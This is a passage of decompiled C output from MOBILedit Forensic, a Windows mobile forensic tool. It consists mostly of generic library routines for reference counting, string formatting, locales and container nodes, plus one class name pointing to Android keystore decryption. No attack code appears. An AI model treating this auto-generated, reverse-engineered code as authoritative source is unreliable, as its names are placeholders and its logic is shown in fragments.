undefined8 * FUN_140432d50(undefined8 *param_1,undefined8 *param_2)

{
  *param_1 = 0;
  param_1[1] = *param_2;
  *param_1 = 0x3000000000000000;
  return param_1;
}


/* [VA: 0x140432d70 | MOBILeditForensic.exe.c:691709] */
undefined8 * FUN_140432d70(undefined8 *param_1,undefined8 *param_2)

{
  int *piVar1;
  undefined8 *puVar2;
  undefined8 local_20;
  undefined8 uStack_18;
  
  puVar2 = (undefined8 *)FUN_140e361a4(0x48);
  if (puVar2 == (undefined8 *)0x0) {
    puVar2 = (undefined8 *)0x0;
  }
  else {
    *puVar2 = 0;
    puVar2[1] = 0;
    *(undefined4 *)(puVar2 + 1) = 1;
    *(undefined4 *)((longlong)puVar2 + 0xc) = 1;
    *puVar2 = std::_Ref_count_obj2<>::vftable;
    if (param_2[1] != 0) {
      LOCK();
      piVar1 = (int *)(param_2[1] + 8);
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    local_20 = *param_2;
    uStack_18 = param_2[1];
    FUN_140435b60(puVar2 + 2,&local_20);
  }
  param_1[1] = 0;
  *param_1 = puVar2 + 2;
  param_1[1] = puVar2;
  return param_1;
}


/* [VA: 0x140432e20 | MOBILeditForensic.exe.c:691745] */
undefined8 *
FUN_140432e20(undefined8 *param_1,undefined8 *param_2,undefined8 param_3,undefined8 *param_4)

{
  int *piVar1;
  undefined8 *puVar2;
  longlong *plVar3;
  undefined8 *puVar4;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38 [4];
  
  puVar4 = (undefined8 *)0x0;
  puVar2 = (undefined8 *)FUN_140e361a4(0x58);
  if (puVar2 != (undefined8 *)0x0) {
    plVar3 = FUN_140293c50(local_38,param_4);
    if (param_2[1] != 0) {
      LOCK();
      piVar1 = (int *)(param_2[1] + 8);
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    local_48 = *param_2;
    uStack_40 = param_2[1];
    puVar4 = FUN_140435c20(puVar2,&local_48,param_3,plVar3);
  }
  *param_1 = puVar4;
  return param_1;
}


/* [VA: 0x140432ed0 | MOBILeditForensic.exe.c:691777] */
undefined8 *
FUN_140432ed0(undefined8 *param_1,undefined8 *param_2,undefined8 param_3,undefined8 *param_4)

{
  int *piVar1;
  longlong *plVar2;
  int iVar3;
  void *pvVar4;
  longlong lVar5;
  undefined8 *puVar6;
  longlong *plVar7;
  longlong *plVar8;
  void *pvVar9;
  undefined8 *puVar10;
  undefined8 local_98;
  longlong *plStack_90;
  undefined8 local_88;
  longlong *plStack_80;
  longlong *local_70;
  undefined8 *local_68;
  undefined8 *local_60;
  undefined8 local_58 [4];
  undefined8 local_38 [4];
  
  puVar10 = (undefined8 *)0x0;
  puVar6 = (undefined8 *)FUN_140e361a4(0x58);
  if (puVar6 != (undefined8 *)0x0) {
    local_60 = puVar6;
    plVar7 = FUN_140293c50(local_58,param_4);
    if (param_2[1] != 0) {
      LOCK();
      piVar1 = (int *)(param_2[1] + 8);
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    local_98 = *param_2;
    plStack_90 = (longlong *)param_2[1];
    local_68 = &local_98;
    local_70 = plVar7;
    plVar8 = FUN_140293c50(local_38,plVar7);
    if (plStack_90 != (longlong *)0x0) {
      LOCK();
      *(int *)(plStack_90 + 1) = (int)plStack_90[1] + 1;
      UNLOCK();
    }
    local_88 = local_98;
    plStack_80 = plStack_90;
    FUN_140435f80(puVar6,&local_88,param_3,plVar8);
    plVar8 = plStack_90;
    *puVar6 = androidDecrypt::support::_anon_710D5312::CKeystoreDirLoader::vftable;
    puVar6[8] = 0;
    puVar6[9] = 0;
    puVar6[10] = 0;
    if (plStack_90 != (longlong *)0x0) {
      LOCK();
      plVar2 = plStack_90 + 1;
      lVar5 = *plVar2;
      *(int *)plVar2 = (int)*plVar2 + -1;
      UNLOCK();
      if ((int)lVar5 == 1) {
        (**(code **)*plStack_90)(plStack_90);
        LOCK();
        piVar1 = (int *)((longlong)plVar8 + 0xc);
        iVar3 = *piVar1;
        *piVar1 = *piVar1 + -1;
        UNLOCK();
        if (iVar3 == 1) {
          (**(code **)(*plVar8 + 8))(plVar8);
        }
      }
    }
    if (0xf < (ulonglong)plVar7[3]) {
      pvVar4 = (void *)*plVar7;
      pvVar9 = pvVar4;
      if ((0xfff < plVar7[3] + 1U) &&
         (pvVar9 = *(void **)((longlong)pvVar4 + -8),
         0x1f < (ulonglong)((longlong)pvVar4 + (-8 - (longlong)pvVar9)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pvVar9);
    }
    plVar7[2] = 0;
    plVar7[3] = 0xf;
    *(undefined1 *)plVar7 = 0;
    puVar10 = puVar6;
  }
  *param_1 = puVar10;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140433430 | MOBILeditForensic.exe.c:691872] */
void FUN_140433430(longlong *param_1,undefined8 *param_2)

{
  longlong *plVar1;
  void *pvVar2;
  undefined1 auStack_58 [32];
  void *local_38 [3];
  ulonglong local_20;
  ulonglong local_18;
  
  if ((param_1 != (longlong *)0x0) &&
     (local_18 = DAT_143526600 ^ (ulonglong)auStack_58, param_2 != (undefined8 *)0x0)) {
    plVar1 = FUN_140482640(local_38,param_2);
    FUN_14030e920(param_1,plVar1);
    if (0xf < local_20) {
      pvVar2 = local_38[0];
      if ((0xfff < local_20 + 1) &&
         (pvVar2 = *(void **)((longlong)local_38[0] + -8),
         0x1f < (ulonglong)((longlong)local_38[0] + (-8 - (longlong)pvVar2)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pvVar2);
    }
  }
  return;
}


/* [VA: 0x1404336d0 | MOBILeditForensic.exe.c:691902] */
facet * FUN_1404336d0(longlong param_1)

{
  longlong lVar1;
  __uint64 _Var2;
  _Locimp *p_Var3;
  facet *pfVar4;
  undefined **ppuVar5;
  _Locinfo *p_Var6;
  facet *pfVar7;
  facet *pfVar8;
  _Lockit local_res10 [8];
  facet *local_res18;
  _Locinfo local_98 [112];
  
  pfVar7 = (facet *)0x0;
  std::_Lockit::_Lockit(local_res10,0);
  pfVar4 = DAT_143665fd0;
  _Var2 = std::locale::id::operator_unsigned___int64((id *)id_exref);
  lVar1 = *(longlong *)(param_1 + 8);
  pfVar8 = pfVar7;
  if ((_Var2 < *(ulonglong *)(lVar1 + 0x18)) &&
     (pfVar8 = *(facet **)(_Var2 * 8 + *(longlong *)(lVar1 + 0x10)), pfVar8 != (facet *)0x0))
  goto LAB_140433804;
  if (*(char *)(lVar1 + 0x24) == '\0') {
LAB_140433752:
    if (pfVar8 != (facet *)0x0) goto LAB_140433804;
  }
  else {
    p_Var3 = std::locale::_Getgloballocale();
    if (_Var2 < *(ulonglong *)(p_Var3 + 0x18)) {
      pfVar8 = *(facet **)(_Var2 * 8 + *(longlong *)(p_Var3 + 0x10));
      goto LAB_140433752;
    }
  }
  pfVar8 = pfVar4;
  if (pfVar4 == (facet *)0x0) {
    pfVar4 = (facet *)FUN_140e361a4(0x30);
    pfVar8 = pfVar7;
    local_res18 = pfVar4;
    if (pfVar4 != (facet *)0x0) {
      if (*(longlong *)(param_1 + 8) == 0) {
        ppuVar5 = &PTR_143021428;
      }
      else {
        ppuVar5 = (undefined **)
                  std::_Yarn<char>::c_str((_Yarn<char> *)(*(longlong *)(param_1 + 8) + 0x28));
      }
      p_Var6 = (_Locinfo *)std::_Locinfo::_Locinfo(local_98,(char *)ppuVar5);
      pfVar7 = FUN_140435180(pfVar4,p_Var6,0,'\x01');
      pfVar8 = (facet *)0x1;
    }
    if (pfVar8 != (facet *)0x0) {
      std::_Locinfo::~_Locinfo(local_98);
    }
    FUN_140e341f4(pfVar7);
    (**(code **)(*(longlong *)pfVar7 + 8))(pfVar7);
    pfVar8 = pfVar7;
    DAT_143665fd0 = pfVar7;
  }
LAB_140433804:
  std::_Lockit::~_Lockit(local_res10);
  return pfVar8;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140433830 | MOBILeditForensic.exe.c:691971] */
undefined8 * FUN_140433830(undefined8 *param_1,longlong *param_2,ulonglong *param_3)

{
  ulonglong uVar1;
  ulonglong uVar2;
  byte bVar3;
  ulonglong uVar4;
  ulonglong uVar5;
  undefined1 auStack_1d8 [36];
  undefined4 local_1b4;
  undefined8 *local_1b0;
  longlong local_1a8;
  longlong lStack_1a0;
  longlong local_198;
  longlong lStack_190;
  undefined8 local_188;
  undefined8 uStack_180;
  undefined ***local_178;
  ulonglong local_170;
  ulonglong uStack_168;
  undefined8 local_160;
  undefined **local_158;
  undefined1 *local_150;
  longlong local_148;
  undefined8 local_140;
  undefined8 *local_138;
  undefined1 local_130 [264];
  ulonglong local_28;
  
  local_28 = DAT_143526600 ^ (ulonglong)auStack_1d8;
  uVar4 = 0;
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  param_1[3] = 0xf;
  *(undefined1 *)param_1 = 0;
  local_1b4 = 1;
  uVar1 = *param_3;
  if (uVar1 != 0) {
    uVar5 = uVar4;
    do {
      uVar2 = *(ulonglong *)(param_3[1] + uVar5 * 8);
      bVar3 = (byte)(uVar2 >> 0x3c);
      if (bVar3 == 0xc) {
        uVar4 = uVar4 + *(longlong *)(param_3[1] + (uVar2 & 0xfffffffffffffff) + 8 + uVar1 * 8);
      }
      else if (bVar3 == 0xb) {
        uVar4 = uVar4 + 0x20;
      }
      else {
        uVar4 = uVar4 + 8;
      }
      uVar5 = uVar5 + 1;
    } while (uVar5 < uVar1);
  }
  local_1b0 = param_1;
  if ((ulonglong)param_1[3] < uVar4 + param_2[1]) {
    FUN_14030e560(param_1,uVar4 + param_2[1]);
    param_1[2] = 0;
  }
  local_150 = local_130;
  local_148 = 0;
  local_140 = 0x100;
  local_158 = std::_Fmt_iterator_buffer<>::vftable;
  local_198 = *param_2;
  lStack_190 = param_2[1];
  local_188 = 0;
  uStack_180 = 0;
  local_178 = &local_158;
  local_170 = *param_3;
  uStack_168 = param_3[1];
  local_160 = 0;
  local_1a8 = *param_2;
  lStack_1a0 = param_2[1];
  local_138 = param_1;
  FUN_1404290e0(&local_1a8,&local_198);
  FUN_14043c350((longlong)&local_158);
  local_158 = std::_Fmt_iterator_buffer<>::vftable;
  if (local_148 != 0) {
    FUN_14043c350((longlong)&local_158);
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x1404339e0 | MOBILeditForensic.exe.c:692059] */
undefined8 *
FUN_1404339e0(undefined8 *param_1,undefined8 param_2,longlong *param_3,undefined8 *param_4)

{
  undefined1 auStack_1b8 [32];
  longlong local_198;
  longlong lStack_190;
  longlong local_188;
  longlong lStack_180;
  undefined8 local_178;
  undefined8 uStack_170;
  undefined ***local_168;
  undefined8 local_160;
  undefined8 uStack_158;
  undefined8 local_150;
  undefined **local_148;
  undefined1 *local_140;
  longlong local_138;
  undefined8 local_130;
  undefined8 local_128;
  undefined1 local_120 [264];
  ulonglong local_18;
  
  local_18 = DAT_143526600 ^ (ulonglong)auStack_1b8;
  local_140 = local_120;
  local_138 = 0;
  local_130 = 0x100;
  local_148 = std::_Fmt_iterator_buffer<>::vftable;
  local_188 = *param_3;
  lStack_180 = param_3[1];
  local_178 = 0;
  uStack_170 = 0;
  local_168 = &local_148;
  local_160 = *param_4;
  uStack_158 = param_4[1];
  local_150 = 0;
  local_198 = *param_3;
  lStack_190 = param_3[1];
  local_128 = param_2;
  FUN_1404290e0(&local_198,&local_188);
  FUN_14043c350((longlong)&local_148);
  *param_1 = local_128;
  local_148 = std::_Fmt_iterator_buffer<>::vftable;
  if (local_138 != 0) {
    FUN_14043c350((longlong)&local_148);
  }
  return param_1;
}


/* [VA: 0x140433ad0 | MOBILeditForensic.exe.c:692110] */
longlong * FUN_140433ad0(longlong *param_1,longlong *param_2,undefined1 *param_3)

{
  FUN_14042a900(param_3,param_1,param_2);
  return param_1;
}


/* [VA: 0x140433b00 | MOBILeditForensic.exe.c:692119] */
longlong * FUN_140433b00(longlong *param_1,longlong *param_2,undefined1 *param_3)

{
  FUN_14042adc0(param_3,param_1,param_2);
  return param_1;
}


/* [VA: 0x140433b30 | MOBILeditForensic.exe.c:692128] */
ulonglong FUN_140433b30(undefined8 param_1,undefined1 *param_2)

{
  ulonglong uVar1;
  
  switch(*param_2) {
  case 0:
                    // WARNING: Subroutine does not return
    FUN_14041e810();
  case 1:
    uVar1 = (ulonglong)*(int *)(param_2 + 8);
    if (*(int *)(param_2 + 8) < 0) {
LAB_140433b8b:
                    // WARNING: Subroutine does not return
      FUN_14043e170("Negative precision.");
    }
    break;
  case 2:
    return (ulonglong)*(uint *)(param_2 + 8);
  case 3:
    uVar1 = *(ulonglong *)(param_2 + 8);
    if ((longlong)uVar1 < 0) goto LAB_140433b8b;
    break;
  case 4:
    return *(ulonglong *)(param_2 + 8);
  case 5:
                    // WARNING: Subroutine does not return
    FUN_14041ee70();
  case 6:
                    // WARNING: Subroutine does not return
    FUN_14041d920();
  case 7:
                    // WARNING: Subroutine does not return
    FUN_14041de80();
  case 8:
                    // WARNING: Subroutine does not return
    FUN_14041e010();
  case 9:
                    // WARNING: Subroutine does not return
    FUN_14041e1a0();
  case 10:
                    // WARNING: Subroutine does not return
    FUN_14041e6b0();
  case 0xb:
                    // WARNING: Subroutine does not return
    FUN_14041e360();
  case 0xc:
                    // WARNING: Subroutine does not return
    FUN_14041e960();
  case 0xd:
                    // WARNING: Subroutine does not return
    FUN_14041e9a0();
  default:
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
  return uVar1;
}


/* [VA: 0x140433c50 | MOBILeditForensic.exe.c:692189] */
ulonglong FUN_140433c50(undefined8 param_1,undefined1 *param_2)

{
  ulonglong uVar1;
  
  switch(*param_2) {
  case 0:
                    // WARNING: Subroutine does not return
    FUN_14041e830();
  case 1:
    uVar1 = (ulonglong)*(int *)(param_2 + 8);
    if (*(int *)(param_2 + 8) < 0) {
LAB_140433cab:
                    // WARNING: Subroutine does not return
      FUN_14043e170("Negative width.");
    }
    break;
  case 2:
    return (ulonglong)*(uint *)(param_2 + 8);
  case 3:
    uVar1 = *(ulonglong *)(param_2 + 8);
    if ((longlong)uVar1 < 0) goto LAB_140433cab;
    break;
  case 4:
    return *(ulonglong *)(param_2 + 8);
  case 5:
                    // WARNING: Subroutine does not return
    FUN_14041ee90();
  case 6:
                    // WARNING: Subroutine does not return
    FUN_14041d940();
  case 7:
                    // WARNING: Subroutine does not return
    FUN_14041dea0();
  case 8:
                    // WARNING: Subroutine does not return
    FUN_14041e030();
  case 9:
                    // WARNING: Subroutine does not return
    FUN_14041e1c0();
  case 10:
                    // WARNING: Subroutine does not return
    FUN_14041e6d0();
  case 0xb:
                    // WARNING: Subroutine does not return
    FUN_14041e380();
  case 0xc:
                    // WARNING: Subroutine does not return
    FUN_14041e980();
  case 0xd:
                    // WARNING: Subroutine does not return
    FUN_14041e9c0();
  default:
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
  return uVar1;
}


/* [VA: 0x140434260 | MOBILeditForensic.exe.c:692250] */
undefined8 *
FUN_140434260(undefined8 *param_1,undefined4 *param_2,undefined8 *param_3,undefined8 *param_4)

{
  undefined8 uVar1;
  undefined8 *puVar2;
  
  param_1[1] = 0;
  param_1[2] = 0;
  *param_1 = 0;
  *(undefined4 *)(param_1 + 3) = *param_2;
  *param_1 = 0x2000000000000000;
  param_1[1] = 4;
  *(undefined8 *)((longlong)param_1 + 0x1c) = *param_3;
  param_1[1] = param_1[1] & 0xfffffffffffffff | 0x3000000000000000;
  param_1[2] = 0xc;
  puVar2 = param_4;
  if (0xf < (ulonglong)param_4[3]) {
    puVar2 = (undefined8 *)*param_4;
  }
  uVar1 = param_4[2];
  *(undefined8 **)((longlong)param_1 + 0x24) = puVar2;
  *(undefined8 *)((longlong)param_1 + 0x2c) = uVar1;
  param_1[2] = param_1[2] & 0xfffffffffffffff;
  param_1[2] = param_1[2] | 0xc000000000000000;
  return param_1;
}


/* [VA: 0x140434300 | MOBILeditForensic.exe.c:692280] */
undefined8 * FUN_140434300(undefined8 *param_1,undefined8 *param_2)

{
  *param_1 = 0;
  param_1[1] = *param_2;
  *param_1 = 0x3000000000000000;
  return param_1;
}


/* [VA: 0x1404343b0 | MOBILeditForensic.exe.c:692291] */
undefined8 * FUN_1404343b0(undefined8 *param_1,byte *param_2,byte *param_3)

{
  longlong *plVar1;
  longlong local_18 [2];
  
  *param_1 = param_2;
  param_1[1] = param_3;
  param_1[2] = 0;
  *(uint *)(param_1 + 3) = 0;
  if (param_2 != param_3) {
    plVar1 = FUN_14043b2c0(local_18,param_2,param_3,(uint *)(param_1 + 3));
    param_1[2] = *plVar1;
    *(undefined1 *)(param_1 + 4) = 0;
    return param_1;
  }
  *(undefined1 *)(param_1 + 4) = 0;
  return param_1;
}


/* [VA: 0x140434400 | MOBILeditForensic.exe.c:692313] */
undefined8 * FUN_140434400(undefined8 *param_1,byte *param_2,byte *param_3)

{
  longlong *plVar1;
  longlong local_18 [2];
  
  *param_1 = param_2;
  param_1[1] = param_3;
  param_1[2] = 0;
  *(uint *)(param_1 + 3) = 0;
  if (param_2 != param_3) {
    plVar1 = FUN_14043b2c0(local_18,param_2,param_3,(uint *)(param_1 + 3));
    param_1[2] = *plVar1;
    *(undefined1 *)(param_1 + 4) = 0;
    return param_1;
  }
  *(undefined1 *)(param_1 + 4) = 0;
  return param_1;
}


/* [VA: 0x140434450 | MOBILeditForensic.exe.c:692335] */
longlong * FUN_140434450(longlong *param_1,longlong *param_2)

{
  *(undefined1 *)(param_1 + 4) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch((char)param_2[4]) {
  case '\0':
    *param_1 = *param_2;
    *(undefined1 *)(param_1 + 4) = 0;
    break;
  case '\x01':
    *param_1 = *param_2;
    *(undefined1 *)(param_1 + 4) = 1;
    break;
  case '\x02':
    FUN_140293c50(param_1,param_2);
    *(undefined1 *)(param_1 + 4) = 2;
    break;
  case '\x03':
    FUN_14041bf80(param_1,0,param_2);
    *(undefined1 *)(param_1 + 4) = 3;
    break;
  case '\x04':
    *(undefined1 *)(param_1 + 4) = 4;
  }
  return param_1;
}


/* [VA: 0x1404344e0 | MOBILeditForensic.exe.c:692366] */
longlong * FUN_1404344e0(longlong *param_1,longlong *param_2)

{
  *(undefined1 *)(param_1 + 4) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch((char)param_2[4]) {
  case '\0':
    *param_1 = *param_2;
    *(undefined1 *)(param_1 + 4) = 0;
    break;
  case '\x01':
    *param_1 = *param_2;
    *(undefined1 *)(param_1 + 4) = 1;
    break;
  case '\x02':
    FUN_140293c50(param_1,param_2);
    *(undefined1 *)(param_1 + 4) = 2;
    break;
  case '\x03':
    FUN_14041bf80(param_1,0,param_2);
    *(undefined1 *)(param_1 + 4) = 3;
    break;
  case '\x04':
    *(undefined1 *)(param_1 + 4) = 4;
  }
  return param_1;
}


/* [VA: 0x140434570 | MOBILeditForensic.exe.c:692397] */
longlong * FUN_140434570(longlong *param_1,longlong *param_2)

{
  *(undefined1 *)(param_1 + 4) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch((char)param_2[4]) {
  case '\0':
    *param_1 = *param_2;
    *(undefined1 *)(param_1 + 4) = 0;
    break;
  case '\x01':
    *param_1 = *param_2;
    *(undefined1 *)(param_1 + 4) = 1;
    break;
  case '\x02':
    FUN_140293c50(param_1,param_2);
    *(undefined1 *)(param_1 + 4) = 2;
    break;
  case '\x03':
    FUN_14041bf80(param_1,0,param_2);
    *(undefined1 *)(param_1 + 4) = 3;
    break;
  case '\x04':
    *(undefined1 *)(param_1 + 4) = 4;
  }
  return param_1;
}


/* [VA: 0x140434600 | MOBILeditForensic.exe.c:692428] */
longlong * FUN_140434600(longlong *param_1,longlong *param_2)

{
  *(undefined1 *)(param_1 + 4) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch((char)param_2[4]) {
  case '\0':
    *param_1 = *param_2;
    *(undefined1 *)(param_1 + 4) = 0;
    break;
  case '\x01':
    *param_1 = *param_2;
    *(undefined1 *)(param_1 + 4) = 1;
    break;
  case '\x02':
    FUN_140293c50(param_1,param_2);
    *(undefined1 *)(param_1 + 4) = 2;
    break;
  case '\x03':
    FUN_14041bf80(param_1,0,param_2);
    *(undefined1 *)(param_1 + 4) = 3;
    break;
  case '\x04':
    *(undefined1 *)(param_1 + 4) = 4;
  }
  return param_1;
}


/* [VA: 0x140434730 | MOBILeditForensic.exe.c:692459] */
longlong * FUN_140434730(longlong *param_1)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x68);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  return param_1;
}


/* [VA: 0x140434770 | MOBILeditForensic.exe.c:692477] */
longlong * FUN_140434770(longlong *param_1,longlong *param_2)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  *param_1 = *param_2;
  *param_2 = lVar1;
  lVar1 = param_1[1];
  param_1[1] = param_2[1];
  param_2[1] = lVar1;
  return param_1;
}


/* [VA: 0x1404347d0 | MOBILeditForensic.exe.c:692500] */
longlong * FUN_1404347d0(longlong *param_1)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  return param_1;
}


/* [VA: 0x140434830 | MOBILeditForensic.exe.c:692518] */
undefined8 * FUN_140434830(undefined8 *param_1,undefined8 param_2,undefined8 param_3)

{
  longlong lVar1;
  
  *param_1 = param_2;
  param_1[1] = param_3;
  lVar1 = FUN_140e361a4(0x68);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *(longlong *)param_1[1] = lVar1;
  return param_1;
}


/* [VA: 0x140434870 | MOBILeditForensic.exe.c:692536] */
undefined8 * FUN_140434870(undefined8 *param_1,undefined8 param_2,undefined8 param_3)

{
  longlong lVar1;
  
  *param_1 = param_2;
  param_1[1] = param_3;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *(longlong *)param_1[1] = lVar1;
  return param_1;
}


/* [VA: 0x1404348d0 | MOBILeditForensic.exe.c:692554] */
undefined8 * FUN_1404348d0(undefined8 *param_1,undefined8 param_2)

{
  undefined8 uVar1;
  
  *param_1 = param_2;
  param_1[1] = 0;
  uVar1 = FUN_140e361a4(0x68);
  param_1[1] = uVar1;
  return param_1;
}


/* [VA: 0x140434900 | MOBILeditForensic.exe.c:692568] */
undefined8 * FUN_140434900(undefined8 *param_1,undefined8 param_2)

{
  undefined8 uVar1;
  
  *param_1 = param_2;
  param_1[1] = 0;
  uVar1 = FUN_140e361a4(0x58);
  param_1[1] = uVar1;
  return param_1;
}


/* [VA: 0x140434990 | MOBILeditForensic.exe.c:692582] */
undefined8 * FUN_140434990(undefined8 *param_1,byte *param_2,byte *param_3)

{
  longlong *plVar1;
  longlong local_18 [2];
  
  *param_1 = param_2;
  param_1[1] = param_3;
  param_1[2] = 0;
  *(uint *)(param_1 + 3) = 0;
  if (param_2 != param_3) {
    plVar1 = FUN_14043b2c0(local_18,param_2,param_3,(uint *)(param_1 + 3));
    param_1[2] = *plVar1;
  }
  return param_1;
}


/* [VA: 0x140434d70 | MOBILeditForensic.exe.c:692601] */
undefined8 *
FUN_140434d70(undefined8 *param_1,undefined8 *param_2,ulonglong param_3,ulonglong param_4)

{
  ulonglong uVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  param_1[3] = 0;
  if (param_3 <= (ulonglong)param_2[2]) {
    uVar1 = param_2[2] - param_3;
    if (uVar1 < param_4) {
      param_4 = uVar1;
    }
    if (0xf < (ulonglong)param_2[3]) {
      param_2 = (undefined8 *)*param_2;
    }
    FUN_1400ff800(param_1,(void *)((longlong)param_2 + param_3),param_4);
    return param_1;
  }
                    // WARNING: Subroutine does not return
  FUN_140313790();
}


/* [VA: 0x140434dc0 | MOBILeditForensic.exe.c:692628] */
undefined8 *
FUN_140434dc0(undefined8 *param_1,undefined8 param_2,undefined8 param_3,void *param_4,size_t param_5
             ,void *param_6,size_t param_7)

{
  undefined1 *puVar1;
  ulonglong uVar2;
  undefined1 *puVar3;
  longlong lVar4;
  undefined8 *puVar5;
  undefined8 *_Dst;
  ulonglong uVar6;
  
  puVar5 = (undefined8 *)0x0;
  *param_1 = 0;
  param_1[1] = 0;
  uVar6 = 0xf;
  param_1[2] = 0;
  param_1[3] = 0;
  uVar2 = param_5 + param_7;
  _Dst = param_1;
  if (uVar2 < 0x10) goto LAB_140434e94;
  uVar6 = uVar2 | 0xf;
  if (uVar6 < 0x8000000000000000) {
    if (uVar6 < 0x16) {
      uVar6 = 0x16;
    }
    puVar1 = (undefined1 *)(uVar6 + 1);
    if (puVar1 != (undefined1 *)0x0) {
      if ((undefined1 *)0xfff < puVar1) {
        puVar3 = (undefined1 *)(uVar6 + 0x28);
        if (puVar3 <= puVar1) {
                    // WARNING: Subroutine does not return
          FUN_1400eab20();
        }
        goto LAB_140434e36;
      }
      puVar5 = (undefined8 *)FUN_140e361a4((size_t)puVar1);
    }
  }
  else {
    puVar3 = &DAT_8000000000000027;
    uVar6 = 0x7fffffffffffffff;
LAB_140434e36:
    lVar4 = FUN_140e361a4((size_t)puVar3);
    if (lVar4 == 0) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    puVar5 = (undefined8 *)(lVar4 + 0x27U & 0xffffffffffffffe0);
    puVar5[-1] = lVar4;
  }
  *param_1 = puVar5;
  _Dst = puVar5;
LAB_140434e94:
  param_1[2] = uVar2;
  param_1[3] = uVar6;
  memcpy(_Dst,param_4,param_5);
  memcpy((void *)((longlong)_Dst + param_5),param_6,param_7);
  *(undefined1 *)((longlong)_Dst + uVar2) = 0;
  return param_1;
}


/* [VA: 0x140434ef0 | MOBILeditForensic.exe.c:692693] */
undefined8 * FUN_140434ef0(undefined8 *param_1)

{
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  param_1[3] = 0xf;
  *(undefined1 *)param_1 = 0;
  return param_1;
}


/* [VA: 0x140434f70 | MOBILeditForensic.exe.c:692706] */
longlong * FUN_140434f70(longlong *param_1)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x68);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  return param_1;
}


/* [VA: 0x140434fb0 | MOBILeditForensic.exe.c:692724] */
longlong * FUN_140434fb0(longlong *param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  char cVar1;
  longlong *plVar2;
  longlong *plVar3;
  longlong lVar4;
  longlong *plVar5;
  longlong lVar6;
  undefined8 *puVar7;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar6 = FUN_140e361a4(0x68);
  *(longlong *)lVar6 = lVar6;
  *(longlong *)(lVar6 + 8) = lVar6;
  *(longlong *)(lVar6 + 0x10) = lVar6;
  *(undefined2 *)(lVar6 + 0x18) = 0x101;
  *param_1 = lVar6;
  puVar7 = FUN_140420610(param_1,*(undefined8 **)(*param_2 + 8),lVar6,param_4);
  *(undefined8 **)(*param_1 + 8) = puVar7;
  param_1[1] = param_2[1];
  plVar2 = (longlong *)*param_1;
  plVar3 = (longlong *)plVar2[1];
  if (*(char *)((longlong)plVar3 + 0x19) == '\0') {
    cVar1 = *(char *)(*plVar3 + 0x19);
    plVar5 = (longlong *)*plVar3;
    while (cVar1 == '\0') {
      cVar1 = *(char *)(*plVar5 + 0x19);
      plVar3 = plVar5;
      plVar5 = (longlong *)*plVar5;
    }
    *plVar2 = (longlong)plVar3;
    lVar6 = *(longlong *)(*param_1 + 8);
    lVar4 = *(longlong *)(lVar6 + 0x10);
    cVar1 = *(char *)(lVar4 + 0x19);
    while (cVar1 == '\0') {
      cVar1 = *(char *)(*(longlong *)(lVar4 + 0x10) + 0x19);
      lVar6 = lVar4;
      lVar4 = *(longlong *)(lVar4 + 0x10);
    }
    *(longlong *)(*param_1 + 0x10) = lVar6;
  }
  else {
    *plVar2 = (longlong)plVar2;
    *(longlong *)(*param_1 + 0x10) = *param_1;
  }
